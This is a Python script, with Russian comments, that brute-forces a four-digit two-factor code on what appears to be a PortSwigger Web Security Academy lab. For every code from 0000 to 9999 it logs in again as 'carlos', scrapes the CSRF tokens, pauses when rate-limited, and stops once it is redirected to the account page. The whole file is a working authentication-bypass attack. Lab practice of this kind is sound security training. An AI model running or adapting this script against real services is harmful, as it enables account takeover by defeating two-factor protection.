import requests
import time
import os
import sys

BASE_URL = "https://0a5000d20386c76e844e1904001000a3.web-security-academy.net"
USERNAME = "carlos"
PASSWORD = "montoya"
STOP_FILE = "success.txt"

session = requests.Session()
session.headers.update({
    "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
    "Connection": "keep-alive"
})

def get_csrf(html):
    if 'name="csrf" value="' in html:
        return html.split('name="csrf" value="')[1].split('"')[0]
    return None

def run_attack():
    # Если файл успеха остался от прошлого раза, удаляем его
    if os.path.exists(STOP_FILE):
        os.remove(STOP_FILE)
        
    print(f"[*] Старт атаки на {BASE_URL}")
    start_time = time.time()
    attempt = 0
    
    for code in range(10000):
        # Проверяем, не нашел ли код другой поток
        if os.path.exists(STOP_FILE):
            print(f"\n[!] Остановка: код уже найден другим потоком!")
            sys.exit(0)

        code_str = f"{code:04d}"
        attempt += 1
        
        try:
            r = session.get(f"{BASE_URL}/login", timeout=10)
            csrf_login = get_csrf(r.text)
            
            r = session.post(f"{BASE_URL}/login", data={
                "csrf": csrf_login,
                "username": USERNAME,
                "password": PASSWORD
            }, allow_redirects=False, timeout=10)
            
            if r.status_code == 429:
                print(f"[!] 429 Too Many Requests! Ждем 2 секунды... (Код {code_str} пропущен)")
                time.sleep(2)
                continue
            
            r = session.get(f"{BASE_URL}/login2", timeout=10)
            csrf_2fa = get_csrf(r.text)
            
            r = session.post(f"{BASE_URL}/login2", data={
                "csrf": csrf_2fa,
                "mfa-code": code_str
            }, allow_redirects=False, timeout=10)
            
            if r.status_code == 429:
                print(f"[!] 429 Too Many Requests на 2FA! Ждем 2 секунды...")
                time.sleep(2)
                continue
                
            if r.status_code == 302 and "/my-account" in r.headers.get("Location", ""):
                elapsed = time.time() - start_time
                print(f"\n[+] УСПЕХ! Код: {code_str} (Попытка {attempt}, Время: {elapsed:.1f} сек)")
                
                # Создаем файл-маркер для остальных потоков
                with open(STOP_FILE, "w") as f:
                    f.write(code_str)
                print(f"[*] Создан файл {STOP_FILE}. Программа завершает работу.")
                
                # Жесткий выход из программы
                sys.exit(0) 
            else:
                print(f"[{attempt}] Код: {code_str} | Ответ: {r.status_code} (Неверно)")
                
        except requests.RequestException as e:
            print(f"[!] Сетевая ошибка на коде {code_str}: {e}")
            time.sleep(1)
            continue

    print("\n[-] Перебор 10000 кодов завершен, но код не найден. Запусти скрипт еще раз.")

if __name__ == "__main__":
    run_attack()